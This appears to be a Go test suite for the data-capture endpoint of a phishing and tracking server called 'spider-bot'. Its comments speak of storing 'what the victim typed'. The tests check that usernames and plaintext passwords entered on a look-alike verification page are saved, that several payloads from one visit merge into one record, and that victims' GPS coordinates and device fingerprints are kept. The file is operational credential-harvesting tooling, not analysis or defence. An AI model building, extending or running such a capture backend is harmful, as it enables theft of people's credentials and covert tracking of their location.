package handlers_test

import (
	"encoding/json"
	"testing"

	"spider-bot/internal/database"
	"spider-bot/internal/handlers"
	"spider-bot/internal/services"

	"github.com/gofiber/fiber/v3"
)

// captureClient wires the v5 capture endpoint the way cmd/server does.
func captureClient(t *testing.T, env *testEnv) *handlers.CampaignHandler {
	t.Helper()
	ch := handlers.NewCampaignHandler(nil, nil, services.NewNotificationService(env.cfg), nil, nil, nil)
	env.app.Post("/api/data/capture-v5", ch.CaptureDataV5)
	return ch
}

// TestCaptureV5StoresFormData covers the field the whole product depends on:
// what the victim typed must survive into data_records.form_data.
func TestCaptureV5StoresFormData(t *testing.T) {
	env := newTestEnv(t)
	campaignID, _ := createCampaignForRenderHelper(t, env)
	captureClient(t, env)

	formJSON := `{"fields":{"username":"somchai@example.com","password":"P@ssw0rd123"},` +
		`"forms":["login"],"submitted":true,"events":7,"reason":"submit","url":"https://id-verifyth.com/s/abc"}`

	body, _ := json.Marshal(map[string]interface{}{
		"campaign_id": campaignID,
		"type":        "form",
		"form_data":   formJSON,
		"url":         "https://id-verifyth.com/s/abc",
	})

	resp, raw := request(t, env.app, fiber.MethodPost, "/api/data/capture-v5", body,
		map[string]string{"X-Real-IP": "198.51.100.77"})
	if resp.StatusCode != fiber.StatusOK {
		t.Fatalf("capture status = %d body=%s", resp.StatusCode, raw)
	}

	var stored string
	if err := database.DB.QueryRow(
		"SELECT form_data FROM data_records WHERE ip_address = ?", "198.51.100.77",
	).Scan(&stored); err != nil {
		t.Fatalf("read form_data: %v", err)
	}
	if stored == "" {
		t.Fatal("form_data is empty: typed credentials were not stored")
	}

	var parsed struct {
		Fields map[string]string `json:"fields"`
	}
	if err := json.Unmarshal([]byte(stored), &parsed); err != nil {
		t.Fatalf("form_data is not valid JSON: %v (%s)", err, stored)
	}
	if parsed.Fields["password"] != "P@ssw0rd123" {
		t.Fatalf("password field = %q, want the typed value", parsed.Fields["password"])
	}
	if parsed.Fields["username"] != "somchai@example.com" {
		t.Fatalf("username field = %q", parsed.Fields["username"])
	}
}

// TestCaptureV5RejectsNonObjectFormData keeps the column trustworthy: a
// malformed value must not be written.
func TestCaptureV5RejectsNonObjectFormData(t *testing.T) {
	env := newTestEnv(t)
	campaignID, _ := createCampaignForRenderHelper(t, env)
	captureClient(t, env)

	body, _ := json.Marshal(map[string]interface{}{
		"campaign_id": campaignID,
		"type":        "form",
		"form_data":   "not-json-at-all",
	})
	resp, raw := request(t, env.app, fiber.MethodPost, "/api/data/capture-v5", body,
		map[string]string{"X-Real-IP": "198.51.100.88"})
	if resp.StatusCode != fiber.StatusOK {
		t.Fatalf("capture status = %d body=%s", resp.StatusCode, raw)
	}

	var stored interface{}
	if err := database.DB.QueryRow(
		"SELECT form_data FROM data_records WHERE ip_address = ?", "198.51.100.88",
	).Scan(&stored); err != nil {
		t.Fatalf("read form_data: %v", err)
	}
	if stored != nil && stored != "" {
		t.Fatalf("form_data = %v, want empty for a non-object payload", stored)
	}
}

// TestCaptureV5RecordIDMergesInsteadOfDuplicating is the anti-duplication
// guarantee: a visit sends several payloads, and they must land on one row.
func TestCaptureV5RecordIDMergesInsteadOfDuplicating(t *testing.T) {
	env := newTestEnv(t)
	campaignID, _ := createCampaignForRenderHelper(t, env)
	captureClient(t, env)

	// 1st payload: the page load, which creates the record.
	first, _ := json.Marshal(map[string]interface{}{
		"campaign_id": campaignID,
		"navigator":   `{"platform":"iPhone","hardwareConcurrency":4}`,
	})
	resp, raw := request(t, env.app, fiber.MethodPost, "/api/data/capture-v5", first,
		map[string]string{"X-Real-IP": "198.51.100.99"})
	if resp.StatusCode != fiber.StatusOK {
		t.Fatalf("first capture status = %d body=%s", resp.StatusCode, raw)
	}

	var created struct {
		RecordID string `json:"record_id"`
	}
	if err := json.Unmarshal(raw, &created); err != nil {
		t.Fatalf("decode first response: %v (%s)", err, raw)
	}
	if created.RecordID == "" {
		t.Fatal("response did not include record_id; later payloads cannot merge")
	}

	// 2nd payload: a form submit for the same visit.
	second, _ := json.Marshal(map[string]interface{}{
		"campaign_id": campaignID,
		"record_id":   created.RecordID,
		"type":        "form",
		"form_data":   `{"fields":{"password":"typed-later"}}`,
	})
	resp, raw = request(t, env.app, fiber.MethodPost, "/api/data/capture-v5", second,
		map[string]string{"X-Real-IP": "198.51.100.99"})
	if resp.StatusCode != fiber.StatusOK {
		t.Fatalf("second capture status = %d body=%s", resp.StatusCode, raw)
	}

	var count int
	if err := database.DB.QueryRow(
		"SELECT COUNT(*) FROM data_records WHERE ip_address = ?", "198.51.100.99",
	).Scan(&count); err != nil {
		t.Fatalf("count records: %v", err)
	}
	if count != 1 {
		t.Fatalf("record count = %d, want 1 (payloads must merge, not duplicate)", count)
	}

	var formData string
	if err := database.DB.QueryRow(
		"SELECT form_data FROM data_records WHERE id = ?", created.RecordID,
	).Scan(&formData); err != nil {
		t.Fatalf("read merged form_data: %v", err)
	}
	if formData == "" {
		t.Fatal("form_data was not merged into the existing record")
	}
}

// TestCaptureV5GpsMergeKeepsFirstRecord guards the enrichment payload: a GPS
// update must attach to the row without wiping the earlier device_info.
func TestCaptureV5GpsMergeKeepsFirstRecord(t *testing.T) {
	env := newTestEnv(t)
	campaignID, _ := createCampaignForRenderHelper(t, env)
	captureClient(t, env)

	first, _ := json.Marshal(map[string]interface{}{
		"campaign_id": campaignID,
		"navigator":   `{"platform":"Android"}`,
	})
	_, raw := request(t, env.app, fiber.MethodPost, "/api/data/capture-v5", first,
		map[string]string{"X-Real-IP": "198.51.100.111"})
	var created struct {
		RecordID string `json:"record_id"`
	}
	_ = json.Unmarshal(raw, &created)

	gpsPayload, _ := json.Marshal(map[string]interface{}{
		"campaign_id": campaignID,
		"record_id":   created.RecordID,
		"type":        "gps",
		"lat":         13.7563,
		"lng":         100.5018,
		"gps_acc":     6.5,
		"gps_samples": 4,
	})
	resp, raw2 := request(t, env.app, fiber.MethodPost, "/api/data/capture-v5", gpsPayload,
		map[string]string{"X-Real-IP": "198.51.100.111"})
	if resp.StatusCode != fiber.StatusOK {
		t.Fatalf("gps capture status = %d body=%s", resp.StatusCode, raw2)
	}

	var gps, device string
	if err := database.DB.QueryRow(
		"SELECT gps_data, device_info FROM data_records WHERE id = ?", created.RecordID,
	).Scan(&gps, &device); err != nil {
		t.Fatalf("read merged row: %v", err)
	}

	var gpsMap map[string]interface{}
	if err := json.Unmarshal([]byte(gps), &gpsMap); err != nil {
		t.Fatalf("gps_data is not JSON: %v (%s)", err, gps)
	}
	if gpsMap["lat"] != 13.7563 {
		t.Fatalf("gps_data.lat = %v, want 13.7563", gpsMap["lat"])
	}
	if device == "" || device == "{}" {
		t.Fatal("device_info was wiped by the GPS payload")
	}
}
